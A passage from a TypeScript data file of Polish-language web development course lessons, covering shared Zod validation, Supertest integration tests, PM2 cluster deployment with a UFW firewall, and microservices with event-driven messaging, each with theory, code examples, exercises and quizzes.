          goodCode: 'if (res.status === 401 && !req.url.includes("/auth/refresh")) return refreshAndRetry(req);',
        },
      ],
      practicalTask: {
        title: 'Budowa warstwy apiClient dla aplikacji SPA',
        brief: 'Napisz moduł klienta HTTP z obsługą tokenów i błędów sieciowych.',
        steps: ['Stwórz funkcję pomocniczą request<T>()', 'Dodaj automatyczne parsowanie JSON', 'Obsłuż wygaśnięcie sesji (401)'],
        deliverable: 'Typowany klient HTTP gotowy do współpracy z TanStack Query.',
      },
      completionCriteria: ['Zaliczenie ćwiczenia z interceptorem 401', 'Wynik min. 80% w quizie'],
    },
    {
      id: 'fullstack-5',
      moduleId: 11,
      moduleTitle: 'Full Stack — Integracja Całego Ekosystemu',
      title: 'Zaawansowane Formularze Full Stack: Współdzielony schemat Zod (Frontend + Backend)',
      slug: 'formularze-fullstack-wspoldzielony-schemat-zod',
      durationMinutes: 45,
      xpReward: 95,
      order: 5,
      summary: 'Jedno źródło prawdy dla walidacji danych: jak użyć tego samego schematu Zod w formularzu React (natychmiastowy feedback dla użytkownika) oraz w kontrolerze Express (ochrona serwera i bazy danych).',
      objectives: [
        'Definiować współdzielone schematy walidacji Zod i automatycznie wyprowadzać z nich typy TypeScript (z.infer)',
        'Mapować błędy walidacji serwerowej (400 Bad Request) bezpośrednio pod odpowiednimi polami formularza w React',
        'Zabezpieczać formularze przed podwójnym wysłaniem (Idempotency & isSubmitting state)',
      ],
      prerequisites: ['Formularze w React', 'Walidacja Zod w Express'],
      theoryMarkdown: `Walidacja formularzy napisana wyłącznie w Reactcie to jedynie wskazówka UX dla uczciwego użytkownika — każdy atakujący może ominąć przeglądarkę i wysłać dowolny payload prosto z terminala poleceniem \`curl\`. Z kolei walidacja istniejąca wyłącznie na serwerze daje fatalny UX, ponieważ użytkownik dowiaduje się o literówce w haśle dopiero po wykonaniu zapytania sieciowego i oczekiwaniu na odpowiedź. Co gorsza, utrzymywanie dwóch osobnych zestawów reguł (innych w Reactcie, innych w Expressie) niemal zawsze prowadzi do rozbieżności!

**1. Wzorzec Izomorficznej Walidacji (*Shared Zod Schema*):**
Rozwiązaniem jest zdefiniowanie **jednego źródła prawdy** we współdzielonym module \`shared/schemas/authSchema.ts\` za pomocą biblioteki **Zod**:
\`\`\`ts
import { z } from 'zod';

export const RegisterSchema = z.object({
  email: z.string().trim().email('Podaj poprawny adres e-mail'),
  password: z.string().min(8, 'Hasło musi mieć minimum 8 znaków'),
  role: z.enum(['student', 'admin']).default('student'),
});

// Typ TypeScript generuje się automatycznie ze schematu — zero duplikacji:
export type RegisterInput = z.infer<typeof RegisterSchema>;
\`\`\`
Na frontendzie wywołujemy \`RegisterSchema.safeParse(formData)\`, aby natychmiast podświetlić błędne pola pod inputami jeszcze przed wysłaniem żądania. Na backendzie ten sam obiekt \`RegisterSchema\` chroni bazę danych przed błędnym żądaniem, zwracając spójny kod \`400 Bad Request\` oraz mapę błędów pól (\`error.flatten().fieldErrors\`).

**2. Dobre praktyki UX i niezawodności formularzy Full Stack:**
- **Zależne pola (\`.refine()\`):** Walidacja potwierdzenia hasła (\`password === confirmPassword\`) lub zakresu dat zapisujemy wprost w schemacie z opcją \`path\`, wskazującą dokładnie które pole ma wyświetlić błąd.
- **Ochrona przed podwójnym wysłaniem:** Przycisk wyślij blokujemy stanem \`disabled={isSubmitting}\`, a serwer może dodatkowo przyjmować klucz idempotentności przy formularzach płatności lub zamówień.`,
      codeExamples: [
        {
          title: 'Weryfikacja tym samym schematem na serwerze i kliencie',
          language: 'typescript',
          code: `// Na frontendzie przed wysłaniem:
const parsed = RegisterSchema.safeParse(formData);
if (!parsed.success) {
  setFieldErrors(parsed.error.flatten().fieldErrors);
  return;
}

// Na backendzie w kontrolerze Express:
const body = RegisterSchema.parse(req.body); // Gwarantowany typ RegisterInput!`,
          explanation: 'Reguły walidacji nigdy się nie rozjeżdżają między frontendem a backendem.',
        },
      ],
      stepByStepGuide: [
        { step: 1, title: 'Utwórz schemat Zod', description: 'Zdefiniuj reguły długości, formatu email i komunikatów po polsku.' },
        { step: 2, title: 'Wygeneruj typ z.infer<typeof Schema>', description: 'Nie pisz ręcznie zduplikowanego interfejsu TypeScript.' },
        { step: 3, title: 'Użyj safeParse w formularzu i w API', description: 'Wyświetl precyzyjne komunikaty błędów pod polami input.' },
      ],
      interactiveExercise: {
        id: 'ex-fs-5',
        title: 'Formularz z podwójną walidacją i blokadą wysyłki',
        instructions: 'Utwórz formularz <form id="order-form"> z polem <input type="email" required> oraz przyciskiem <button type="submit">Złóż zamówienie</button>. W JS użyj metody safeParse.',
        task: 'Zbuduj formularz z polem email i wywołaniem safeParse w JS.',
        starterCode: {
          html: '<!-- Stwórz formularz #order-form z input type="email" i button type="submit" -->\n',
          css: 'form { display: flex; gap: 10px; background: #0f172a; padding: 16px; border-radius: 10px; }\ninput { padding: 8px 12px; border-radius: 6px; border: 1px solid #334155; background: #1e293b; color: white; }\nbutton { background: #4f46e5; color: white; border: none; padding: 8px 16px; border-radius: 6px; font-weight: bold; }',
          js: '// Wywołaj walidację safeParse dla danych formularza\n',
        },
        solutionCode: {
          html: '<form id="order-form">\n  <input type="email" required placeholder="kursant@akademia.pl" />\n  <button type="submit">Złóż zamówienie</button>\n</form>',
          css: 'form { display: flex; gap: 10px; background: #0f172a; padding: 16px; border-radius: 10px; }\ninput { padding: 8px 12px; border-radius: 6px; border: 1px solid #334155; background: #1e293b; color: white; }\nbutton { background: #4f46e5; color: white; border: none; padding: 8px 16px; border-radius: 6px; font-weight: bold; }',
          js: 'const schema = { safeParse: (val) => ({ success: Boolean(val) }) };\nconst result = schema.safeParse("kursant@akademia.pl");\nconsole.log(result);',
        },
        hints: [
          'Dodaj znacznik <form id="order-form">.',
          'Wewnątrz umieść <input type="email" required> oraz <button type="submit">Złóż zamówienie</button>.',
          'W zakładce JS użyj metody safeParse.',
        ],
        rules: [
          { id: 'r1', description: 'Znacznik form obecny w HTML', ruleType: 'html_tag_exists', target: 'form' },
          { id: 'r2', description: 'Pole input type="email" obecne', ruleType: 'html_contains', target: 'type="email"' },
          { id: 'r3', description: 'Wywołano metodę safeParse w JS', ruleType: 'js_contains', target: 'safeParse' },
        ],
      },
      independentTask: {
        title: 'Walidacja zależnych pól (Potwierdzenie hasła z .refine())',
        instructions: 'Użyj metody .refine((data) => data.password === data.confirmPassword) w schemacie Zod.',
        expectedOutcome: 'Błąd walidacji przypisany dokładnie do pola confirmPassword.',
        starterHint: 'Przekaż obiekt { message: "Hasła muszą być identyczne", path: ["confirmPassword"] } jako drugi argument refine.',
      },
      quiz: [
        {
          id: 'q-fs5-1',
          question: 'Do czego służy konstrukcja "type UserInput = z.infer<typeof UserSchema>" w bibliotece Zod?',
          options: [
            'Automatycznie generuje statyczny typ TypeScript na podstawie zdefiniowanego schematu walidacji runtime',
            'Wysyła zapytanie SQL do bazy danych',
            'Szyfruje hasło użytkownika algorytmem bcrypt',
            'Kompiluje kod Reacta do WebAssembly',
          ],
          correctAnswer: 0,
          explanation: 'z.infer eliminuje duplikację między definicją typu TypeScript a regułami walidacji w czasie wykonywania programu.',
        },
      ],
      commonMistakes: [
        {
          mistake: 'Brak blokady przycisku Submit podczas trwania zapytania POST',
          whyItHappens: 'Użytkownik klika dwukrotnie przycisk na wolnym łączu internetowym.',
          howToFix: 'Zawsze ustawiaj atrybut disabled={isSubmitting} na przycisku wysyłania formularza.',
          badCode: '<button type="submit">Wyślij</button>',
          goodCode: '<button type="submit" disabled={isSubmitting}>{isSubmitting ? "Wysyłanie..." : "Wyślij"}</button>',
        },
      ],
      practicalTask: {
        title: 'Współdzielony walidator rejestracji',
        brief: 'Połącz walidację formularza rejestracji z obsługą błędów 400 z serwera.',
        steps: ['Stwórz schemat Zod', 'Zweryfikuj dane przed wysyłką', 'Wyświetl błędy pól pod inputami'],
        deliverable: 'Kompletny formularz odporny na błędne dane.',
      },
      completionCriteria: ['Zaliczenie ćwiczenia z formularzem i safeParse', 'Wynik min. 80% w quizie'],
    },
  ],

  // Module 12 (Testing): 4th lesson — Integration Testing REST API & Database (Supertest)
  12: [
    {
      id: 'test-4',
      moduleId: 12,
      moduleTitle: 'Testowanie i Jakość Kodu',
      title: 'Testy Integracyjne REST API i Bazy Danych: Supertest, Izolacja i Fabryki Danych',
      slug: 'testy-integracyjne-rest-api-supertest-baza-danych',
      durationMinutes: 50,
      xpReward: 95,
      order: 4,
      summary: 'Środkowe piętro piramidy testów: jak testować prawdziwe endpointy Express.js razem z walidacją Zod, middleware autoryzacji i testową bazą danych za pomocą biblioteki Supertest.',
      objectives: [
        'Pisać testy integracyjne HTTP dla endpointów GET, POST, PATCH i DELETE przy użyciu Supertest',
        'Izolować stan bazy danych między testami (czyszczenie tabel w beforeEach lub transakcje testowe)',
        'Testować scenariusze brzegowe: brak tokenu (401), błędny payload (400) oraz brak uprawnień roli (403)',
      ],
      prerequisites: ['Testy jednostkowe Vitest', 'Backend Express i Prisma ORM'],
      theoryMarkdown: `Testy jednostkowe dają pewność, że pojedyncze funkcje obliczeniowe działają prawidłowo w izolacji. Jednak aplikacja backendowa to zespół połączonych naczyń: router Expressa przekazuje żądanie do middleware autoryzacji JWT, potem do walidatora Zod, kontrolera i w końcu do zapytania SQL / Prisma w prawdziwej bazie PostgreSQL. Błąd może ukryć się dokładnie na styku tych warstw (np. zły status HTTP, brakujące pole w zapytaniu lub błędne mapowanie kolumny).

**1. Testy Integracyjne REST API z biblioteką Supertest:**
Aby przetestować cały łańcuch przetwarzania żądania HTTP w ułamku sekundy, dzielimy aplikację na plik \`app.ts\` (konfiguracja Expressa bez otwierania portu) oraz \`server.ts\` (wywołanie \`app.listen\`). Biblioteka **Supertest** przyjmuje wyeksportowany obiekt \`app\`, symuluje pełne żądania HTTP i pozwala weryfikować kody odpowiedzi, nagłówki (np. ciasteczka \`Set-Cookie\`) oraz ciało JSON:
\`\`\`ts
import request from 'supertest';
import { app } from '../src/app';

test('POST /api/courses zwraca 403 dla studenta i 201 dla admina', async () => {
  const studentRes = await request(app)
    .post('/api/courses')
    .set('Authorization', \`Bearer \${studentToken}\`)
    .send({ title: 'Nowy kurs' });
  expect(studentRes.status).toBe(403);

  const adminRes = await request(app)
    .post('/api/courses')
    .set('Authorization', \`Bearer \${adminToken}\`)
    .send({ title: 'Nowy kurs' });
  expect(adminRes.status).toBe(201);
  expect(adminRes.body.title).toBe('Nowy kurs');
});
\`\`\`

**2. Izolacja bazy testowej i fabryki danych:**
Testy integracyjne muszą zawsze korzystać z **oddzielnej bazy testowej** (\`TEST_DATABASE_URL\`), nigdy z bazy deweloperskiej ani produkcyjnej! Przed każdym scenariuszem (\`beforeEach\`) czyścimy tabele w odpowiedniej kolejności kluczy obcych i używamy czytelnych funkcji pomocniczych (*Data Factories*, np. \`createTestUser()\`), dzięki czemu każdy test jest deterministyczny i niezależny od kolejności uruchamiania.`,
      codeExamples: [
        {
          title: 'Izolacja bazy testowej przed każdym testem integracyjnym',
          language: 'typescript',
          code: `beforeEach(async () => {
  // Czyszczenie tabel w dedykowanej bazie testowej (TEST_DATABASE_URL)
  await prisma.$transaction([
    prisma.enrollment.deleteMany(),
    prisma.course.deleteMany(),
    prisma.user.deleteMany(),
  ]);
});`,
          explanation: 'Każdy test musi startować z czystego, przewidywalnego stanu bazy danych (deterministyczność testów).',
        },
      ],
      stepByStepGuide: [
        { step: 1, title: 'Oddziel app.ts od server.listen()', description: 'Eksportuj instancję Expressa bez otwierania portu sieciowego, aby Supertest mógł z niej korzystać.' },
        { step: 2, title: 'Skonfiguruj osobną bazę testową (.env.test)', description: 'Nigdy nie uruchamiaj testów integracyjnych na bazie deweloperskiej ani produkcyjnej!' },
        { step: 3, title: 'Przetestuj kody 200/201 oraz 400/401/403', description: 'Sprawdzaj zarówno ścieżkę sukcesu (happy path), jak i blokady bezpieczeństwa.' },
      ],
      interactiveExercise: {
        id: 'ex-test-4',
        title: 'Test integracyjny endpointu chronionego rolą Admina',
        instructions: 'W zakładce JS uzupełnij test integracyjny: wywołaj request(app).post("/api/admin") oraz sprawdź asercję status === 403.',
        task: 'Użyj request(app) oraz sprawdzenia 403 w teście integracyjnym.',
        starterCode: {
          html: '<div class="test-runner">Suite: API Integration Tests (Supertest)</div>',
          css: '.test-runner { padding: 14px; background: #0f172a; border: 1px solid #22c55e; color: #bbf7d0; border-radius: 10px; font-family: monospace; }',
          js: '// Napisz wywołanie request(app) i sprawdź kod 403 dla nieautoryzowanego użytkownika\n',
        },
        solutionCode: {
          html: '<div class="test-runner">Suite: API Integration Tests (Supertest)</div>',
          css: '.test-runner { padding: 14px; background: #0f172a; border: 1px solid #22c55e; color: #bbf7d0; border-radius: 10px; font-family: monospace; }',
          js: 'async function runIntegrationTest(request, app) {\n  const res = await request(app).post("/api/admin");\n  return res.status === 403;\n}',
        },
        hints: [
          'Wywołaj request(app) w kodzie JS.',
          'Sprawdź czy status odpowiedzi wynosi 403.',
        ],
        rules: [
          { id: 'r1', description: 'Wywołano request(app)', ruleType: 'js_contains', target: 'request(app)' },
          { id: 'r2', description: 'Zweryfikowano kod HTTP 403', ruleType: 'js_contains', target: '403' },
        ],
      },
      independentTask: {
        title: 'Fabryka danych testowych (User Factory)',
        instructions: 'Napisz funkcję createTestUser(overrides) generującą unikalnego użytkownika w bazie testowej.',
        expectedOutcome: 'Zwięzłe i czytelne przygotowanie danych (Arrange) w każdym teście.',
        starterHint: 'Użyj domyślnych wartości i operatora spread (...overrides).',
      },
      quiz: [
        {
          id: 'q-test4-1',
          question: 'Dlaczego w architekturze Express.js warto rozdzielić definicję aplikacji (app.ts) od uruchomienia nasłuchiwania portu (server.ts z app.listen)?',
          options: [
            'Ponieważ pozwala to bibliotece Supertest zaimportować obiekt app bezpośrednio w pamięci bez kolizji zajętych portów TCP podczas równoległych testów',
            'Ponieważ Express nie obsługuje więcej niż jednego pliku',
            'Ponieważ wymaga tego przeglądarka Chrome',
            'Aby wyłączyć sprawdzanie typów TypeScript',
          ],
          correctAnswer: 0,
          explanation: 'Supertest tworzy własny efemeryczny serwer dla przekazanego obiektu app, co eliminuje błędy EADDRINUSE.',
        },
      ],
      commonMistakes: [
        {
          mistake: 'Współdzielenie stanu bazy danych między kolejnymi testami bez czyszczenia',
          whyItHappens: 'Brak hooka beforeEach / afterEach czyszczącego rekordy.',
          howToFix: 'Zawsze resetuj stan bazy przed każdym testem, aby testy były od siebie w 100% niezależne.',
          badCode: '// Test 2 zakłada, że Test 1 utworzył już użytkownika w bazie...',
          goodCode: 'beforeEach(async () => { await cleanDatabase(); });',
        },
      ],
      practicalTask: {
        title: 'Zestaw testów integracyjnych dla modułu logowania',
        brief: 'Przetestuj endpoint POST /api/auth/login dla poprawnych danych, błędnego hasła i zablokowanego konta.',
        steps: ['Przygotuj użytkownika w bazie testowej', 'Wyślij żądanie przez Supertest', 'Sprawdź kody 200, 401 i 403 oraz ciasteczko Set-Cookie'],
        deliverable: 'Automatyczny test integracyjny chroniący proces uwierzytelniania.',
      },
      completionCriteria: ['Zaliczenie ćwiczenia z Supertest', 'Wynik min. 80% w quizie'],
    },
  ],

  // Module 13 (DevOps & Deployment): 4th lesson — PM2, Cluster Mode, Zero-Downtime Reload & Firewall UFW
  13: [
    {
      id: 'devops-4',
      moduleId: 13,
      moduleTitle: 'Deployment i DevOps — Wdrażanie na Produkcję',
      title: 'Procesy Node.js na produkcji: PM2, tryb Cluster, Zero-Downtime Reload i Firewall UFW',
      slug: 'pm2-cluster-mode-zero-downtime-ufw-linux',
      durationMinutes: 45,
      xpReward: 95,
      order: 4,
      summary: 'Jak utrzymać serwer Node.js przy życiu 24/7 na maszynie Linux VPS: menedżer procesów PM2, wykorzystanie wszystkich rdzeni procesora w trybie Cluster, wdrożenia bez przerwy w działaniu (pm2 reload) oraz zapora sieciowa UFW.',
      objectives: [
        'Skonfigurować plik ecosystem.config.cjs dla menedżera procesów PM2 w trybie cluster (instances: "max")',
        'Wykonywać wdrożenia nowej wersji kodu bez zrywania aktywnych połączeń klientów (pm2 reload)',
        'Zabezpieczyć serwer Ubuntu Linux zaporą UFW (otwarte wyłącznie porty 22/SSH, 80/HTTP i 443/HTTPS)',
      ],
      prerequisites: ['Docker i CI/CD', 'Serwer VPS i Nginx Reverse Proxy'],
      theoryMarkdown: `Uruchomienie aplikacji produkcyjnej poleceniem \`node dist/server.js\` bezpośrednio w terminalu SSH to przepis na awarię: po zamknięciu sesji terminala proces zniknie, nieobsłużony wyjątek całkowicie zatrzyma serwer, a na maszynie z 4 lub 8 rdzeniami CPU proces Node.js wykorzysta moc obliczeniową tylko jednego rdzenia.

**1. Menedżer procesów PM2 i Tryb Cluster:**
**PM2** to produkcyjny nadzorca procesów dla Node.js. Automatycznie restartuje aplikację w razie awarii, zbiera logi z automatyczną rotacją (\`pm2-logrotate\`) i potrafi podnieść procesy po restarcie samego systemu Linux (\`pm2 startup && pm2 save\`). W pliku konfiguracyjnym \`ecosystem.config.cjs\` włączamy tryb **\`cluster\`** z opcją \`instances: 'max'\`, dzięki czemu PM2 uruchamia osobny proces roboczy (*worker*) na każdym rdzeniu CPU i sam rozkłada między nie przychodzący ruch:
\`\`\`js
// ecosystem.config.cjs
module.exports = {
  apps: [{
    name: 'fullstack-academy-api',
    script: './dist/server.js',
    instances: 'max',
    exec_mode: 'cluster',
    env_production: { NODE_ENV: 'production', PORT: 3000 },
  }],
};
\`\`\`
Uwaga architektoniczna: ponieważ każdy proces w klastrze ma odizolowaną pamięć RAM, sesje użytkowników i cache muszą znajdować się w Redisie lub PostgreSQL, nigdy w lokalnej zmiennej \`Map()\`.

**2. Wdrożenia bez przestoju (\`pm2 reload\`) i Firewall UFW:**
Polecenie \`pm2 restart\` zabija wszystkie procesy jednocześnie (użytkownicy widzą błąd 502). Natomiast **\`pm2 reload all\`** podmienia instancje sekwencyjnie jedna po drugiej, utrzymując stałą dostępność serwisu (*Zero-Downtime Reload*). Cały serwer VPS zabezpieczamy dodatkowo zaporą **UFW** (*Uncomplicated Firewall*), blokując domyślnie cały ruch przychodzący i otwierając wyłącznie porty \`22\` (SSH z kluczem) oraz \`80/443\` dla Proxy Nginx.`,
      codeExamples: [
        {
          title: 'Konfiguracja zapory sieciowej UFW na serwerze Ubuntu VPS',
          language: 'bash',
          code: `sudo ufw default deny incoming
sudo ufw default allow outgoing
sudo ufw allow OpenSSH
sudo ufw allow 'Nginx Full'   # Otwiera porty 80 (HTTP) oraz 443 (HTTPS)
sudo ufw enable`,
          explanation: 'Port 3000 aplikacji Node.js pozostaje zamknięty dla świata zewnętrznego — ruch przechodzi wyłącznie przez bezpieczne proxy Nginx na porcie 443.',
        },
      ],
      stepByStepGuide: [
        { step: 1, title: 'Skonfiguruj zaporę UFW', description: 'Zablokuj bezpośredni dostęp z internetu do wewnętrznych portów aplikacji i bazy danych.' },
        { step: 2, title: 'Stwórz plik ecosystem.config.cjs', description: 'Włącz exec_mode: "cluster" oraz instances: "max".' },
        { step: 3, title: 'Zapisz listę procesów na wypadek restartu maszyny', description: 'Uruchom pm2 save oraz pm2 startup.' },
      ],
      interactiveExercise: {
        id: 'ex-devops-4',
        title: 'Konfiguracja klastra PM2 (ecosystem.config)',
        instructions: 'W zakładce JS uzupełnij konfigurację PM2: ustaw exec_mode: "cluster" oraz instances: "max".',
        task: 'Dodaj właściwości exec_mode: "cluster" oraz instances: "max" w konfiguracji JS.',
        starterCode: {
          html: '<div class="pm2-monitor">PM2 Cluster Process Manager: 4 vCPU Active</div>',
          css: '.pm2-monitor { padding: 14px; background: #0f172a; border: 1px solid #38bdf8; color: #e0f2fe; border-radius: 10px; font-family: monospace; }',
          js: 'const pm2Config = {\n  name: "academy-api",\n  // Ustaw exec_mode: "cluster" oraz instances: "max"\n};',
        },
        solutionCode: {
          html: '<div class="pm2-monitor">PM2 Cluster Process Manager: 4 vCPU Active</div>',
          css: '.pm2-monitor { padding: 14px; background: #0f172a; border: 1px solid #38bdf8; color: #e0f2fe; border-radius: 10px; font-family: monospace; }',
          js: 'const pm2Config = {\n  name: "academy-api",\n  exec_mode: "cluster",\n  instances: "max"\n};',
        },
        hints: [
          'Dopisz exec_mode: "cluster".',
          'Dopisz instances: "max".',
        ],
        rules: [
          { id: 'r1', description: 'Tryb exec_mode ustawiony na cluster', ruleType: 'js_contains', target: 'cluster' },
          { id: 'r2', description: 'Liczba instancji ustawiona na max', ruleType: 'js_contains', target: 'max' },
        ],
      },
      independentTask: {
        title: 'Skrypt wdrożeniowy Zero-Downtime',
        instructions: 'Napisz skrypt deploy.sh wykonujący git pull, npm ci, npm run build, npx prisma migrate deploy oraz pm2 reload ecosystem.config.cjs.',
        expectedOutcome: 'Pełne wdrożenie nowej wersji produkcyjnej jedną komendą bez przestoju.',
        starterHint: 'Dodaj flagę set -e na początku skryptu bash, aby przerwać wdrożenie w razie błędu kompilacji.',
      },
      quiz: [
        {
          id: 'q-devops4-1',
          question: 'Czym różni się polecenie "pm2 reload" od "pm2 restart" w trybie klastra?',
          options: [
            'pm2 reload podmienia procesy sekwencyjnie jeden po drugim (Zero-Downtime), natomiast pm2 restart zatrzymuje wszystkie naraz',
            'pm2 reload usuwa bazę danych',
            'pm2 restart działa wyłącznie na systemie Windows',
            'Nie ma między nimi żadnej różnicy',
          ],
          correctAnswer: 0,
          explanation: 'Dzięki pm2 reload zawsze przynajmniej jedna instancja serwera obsługuje ruch podczas aktualizacji.',
        },
      ],
      commonMistakes: [
        {
          mistake: 'Przechowywanie sesji użytkowników w zmiennej w pamięci RAM przy włączonym trybie Cluster',
          whyItHappens: 'Każdy proces roboczy (worker) w klastrze ma własną, odizolowaną pamięć RAM.',
          howToFix: 'W architekturze wieloprocesowej sesje i cache trzymamy w zewnętrznym magazynie (Redis lub baza PostgreSQL) albo stosujemy bezstanowe tokeny JWT.',
          badCode: 'const activeSessions = new Map(); // Zginie przy przełączeniu na inny rdzeń CPU!',
          goodCode: 'await redis.set(`session:${id}`, JSON.stringify(sessionData), "EX", 3600);',
        },
      ],
      practicalTask: {
        title: 'Konfiguracja produkcyjna PM2 i UFW',
        brief: 'Przygotuj konfigurację klastra Node.js i reguły zapory ogniowej.',
        steps: ['Napisz plik ecosystem.config.cjs', 'Zdefiniuj reguły UFW dla SSH i Nginx', 'Skonfiguruj rotację logów pm2-logrotate'],
        deliverable: 'Gotowy przepis na stabilny serwer produkcyjny.',
      },
      completionCriteria: ['Zaliczenie ćwiczenia z konfiguracją klastra PM2', 'Wynik min. 80% w quizie'],
    },
  ],

  // Module 14 (Advanced Full Stack): 4th lesson — Microservices, API Gateway, Message Queues & Horizontal Scaling
  14: [
    {
      id: 'next-4',
      moduleId: 14,
      moduleTitle: 'Zaawansowany Full Stack — Next.js, WebSockets i Cache',
      title: 'Architektura Mikrousług, API Gateway, Komunikacja Event-Driven i Skalowanie Horyzontalne',
      slug: 'mikrouslugi-api-gateway-event-driven-skalowanie',
      durationMinutes: 50,
      xpReward: 100,
      order: 4,
      summary: 'Kiedy monolit przestaje wystarczać: jak wydzielać niezależne mikrousługi, projektować bramę API Gateway, komunikować serwisy asynchronicznie przez brokery zdarzeń i skalować system horyzontalnie za Load Balancerem.',
      objectives: [
        'Porównać architekturę Modularnego Monolitu z rozproszonymi Mikrousługami (zalety, koszty i pułapki)',
        'Zrozumieć rolę API Gateway (routing, uwierzytelnianie brzegowe, Rate Limiting, agregacja odpowiedzi)',
        'Projektować bezstanowe serwisy gotowe na skalowanie horyzontalne (Horizontal Auto-Scaling)',
      ],
      prerequisites: ['Next.js i SSR', 'Redis, BullMQ i WebSockets'],
      theoryMarkdown: `Większość udanych systemów internetowych nie zaczyna od dziesiątek oddzielnych mikrousług, lecz od **Modularnego Monolitu** — jednej aplikacji o bardzo czytelnych granicach między domenami (\`auth\`, \`billing\`, \`courses\`), łatwej do rozwijania i wdrażania przez mały zespół. Dopiero gdy poszczególne moduły zaczynają mieć diametralnie różne wymagania wydajnościowe (np. serwis konwersji wideo potrzebuje serwerów GPU, a katalog kursów skalowania odczytów) lub pracuje nad nimi kilka niezależnych zespołów, wydzielamy **Mikrousługi**.

**1. API Gateway jako pojedynczy punkt wejścia:**
Zamiast zmuszać frontend do pamiętania adresów dziesięciu wewnętrznych serwisów, stawiamy przed nimi bramę **API Gateway**. Przejmuje ona w jednym miejscu obsługę CORS, weryfikację tokenów JWT, *Rate Limiting* oraz trasowanie ruchu do właściwego serwisu w sieci wewnętrznej (np. \`/api/payments/*\` kieruje do \`BillingService\`).

**2. Database-per-Service i komunikacja asynchroniczna (*Event-Driven*):**
Najgorszy antywzorzec to tzw. **Rozproszony Monolit**, w którym pięć mikroserwisów dzieli jedną tabelę albo wykonuje długi łańcuch synchronicznych zapytań REST jeden po drugim (awaria ostatniego serwisu kładzie cały system). Każda usługa powinna mieć własne dane i komunikować zdarzenia asynchronicznie przez broker zdarzeń lub kolejkę (*Pub/Sub*): gdy \`BillingService\` zaksięguje wpłatę, publikuje zdarzenie \`order.paid\`, na które niezależnie reagują \`CourseService\` i \`EmailService\`.

**3. Skalowanie Horyzontalne vs Wertykalne:**
Skalowanie **wertykalne** (*Scale Up*) to dokupienie RAM/CPU jednej maszynie (ma twardy sufit sprzętowy). Skalowanie **horyzontalne** (*Scale Out*) polega na uruchamianiu wielu identycznych, **bezstanowych** instancji aplikacji za Load Balancerem — zapewnia niemal nieograniczoną skalę oraz wysoką dostępność (*High Availability*), bo awaria pojedynczego kontenera nie przerywa pracy systemu.`,
      codeExamples: [
        {
          title: 'Wzorzec publikacji i subskrypcji zdarzenia domenowego (Event Bus)',
          language: 'typescript',
          code: `// Billing Service — po udanej płatności publikuje zdarzenie:
await eventBus.publish('order.paid', {
  orderId: 'ord-901',
  userId: 'user-42',
  courseId: 'fullstack-pro',
  timestamp: Date.now(),
});

// Course Service — niezależnie odbiera zdarzenie i nadaje dostęp:
eventBus.subscribe('order.paid', async (event) => {
  await grantCourseAccess(event.userId, event.courseId);
});`,
          explanation: 'Luźne powiązanie (Loose Coupling): serwis płatności nie musi wiedzieć o istnieniu serwisu mailowego ani certyfikatów.',
        },
      ],
      stepByStepGuide: [
        { step: 1, title: 'Zacznij od Modularnego Monolitu', description: 'Wyznacz czyste granice domenowe wewnątrz jednego repozytorium.' },
        { step: 2, title: 'Zapewnij bezstanowość (Statelessness)', description: 'Nie przechowuj stanu sesji ani plików lokalnie na dysku pojedynczej instancji.' },
        { step: 3, title: 'Wydzielaj wyłącznie wąskie gardła', description: 'Przenieś najbardziej obciążone procesy do osobnych workerów i kolejek.' },
      ],
      interactiveExercise: {
        id: 'ex-next-4',
        title: 'Router bramy API Gateway i publikacja zdarzeń',
        instructions: 'W zakładce JS stwórz obiekt routes mapujący "/api/payments" na serwis płatności oraz wywołaj metodę publish("order.paid").',
        task: 'Zdefiniuj ścieżkę /api/payments oraz wywołanie publish("order.paid") w JS.',
        starterCode: {
          html: '<div class="gateway-box">API Gateway -> [AuthService, BillingService, CourseService]</div>',
          css: '.gateway-box { padding: 14px; background: #0f172a; border: 1px solid #a855f7; color: #f3e8ff; border-radius: 10px; font-family: monospace; }',
          js: '// Zdefiniuj routing "/api/payments" oraz wywołaj eventBus.publish("order.paid")\n',
        },
        solutionCode: {
          html: '<div class="gateway-box">API Gateway -> [AuthService, BillingService, CourseService]</div>',
          css: '.gateway-box { padding: 14px; background: #0f172a; border: 1px solid #a855f7; color: #f3e8ff; border-radius: 10px; font-family: monospace; }',
          js: 'const routes = { "/api/payments": "http://billing-service:4001" };\nconst eventBus = { publish: (topic) => console.log("Published:", topic) };\neventBus.publish("order.paid");',
        },
        hints: [
          'Umieść w kodzie JS ciąg "/api/payments".',
          'Wywołaj publish("order.paid").',
        ],
        rules: [
          { id: 'r1', description: 'Zdefiniowano trasę /api/payments', ruleType: 'js_contains', target: '/api/payments' },
          { id: 'r2', description: 'Opublikowano zdarzenie order.paid', ruleType: 'js_contains', target: 'order.paid' },
        ],
      },
      independentTask: {
        title: 'Wzorzec Circuit Breaker i Idempotentny Konsument Zdarzeń',
        instructions: 'Zabezpiecz subskrybenta zdarzenia order.paid przed dwukrotnym przetworzeniem tej samej wiadomości z kolejki.',
        expectedOutcome: 'Pełna idempotentność przy ponawianiu dostarczania wiadomości (At-Least-Once Delivery).',
        starterHint: 'Zapisuj przetworzony eventId w tabeli processed_events z unikalnym kluczem.',
      },
      quiz: [
        {
          id: 'q-next4-1',
          question: 'Czym różni się skalowanie horyzontalne (Horizontal Scaling) od wertykalnego (Vertical Scaling)?',
          options: [
            'Skalowanie horyzontalne polega na dokładaniu kolejnych instancji serwerów za Load Balancerem, a wertykalne na zwiększaniu RAM/CPU jednej maszyny',
            'Skalowanie horyzontalne zmienia bazę SQL na plik tekstowy',
            'Skalowanie wertykalne wymaga przepisania aplikacji na C++',
            'Oba pojęcia oznaczają to samo',
          ],
          correctAnswer: 0,
          explanation: 'Skalowanie horyzontalne pozwala obsłużyć niemal nieograniczony ruch i zapewnia wysoką dostępność (High Availability) w razie awarii jednej z maszyn.',
        },
      ],
      commonMistakes: [
        {
          mistake: 'Budowanie „Rozproszonego Monolitu” (synchroniczny łańcuch 10 wywołań HTTP między serwisami)',
          whyItHappens: 'Zastąpienie wywołań funkcji bezpośrednimi żądaniami REST między każdym serwisem.',
          howToFix: 'Komunikuj procesy domenowe asynchronicznie przez zdarzenia i kolejki, aby chwilowa niedostępność jednego serwisu nie położyła całego systemu.',
          badCode: '// Serwis A czeka synchronicznie na B, B czeka na C, C czeka na D...',
          goodCode: 'await messageQueue.add("order.created", payload); // Natychmiastowa odpowiedź 202 Accepted',
        },
      ],
      practicalTask: {
        title: 'Projekt architektury System Design dla platformy e-learningowej',
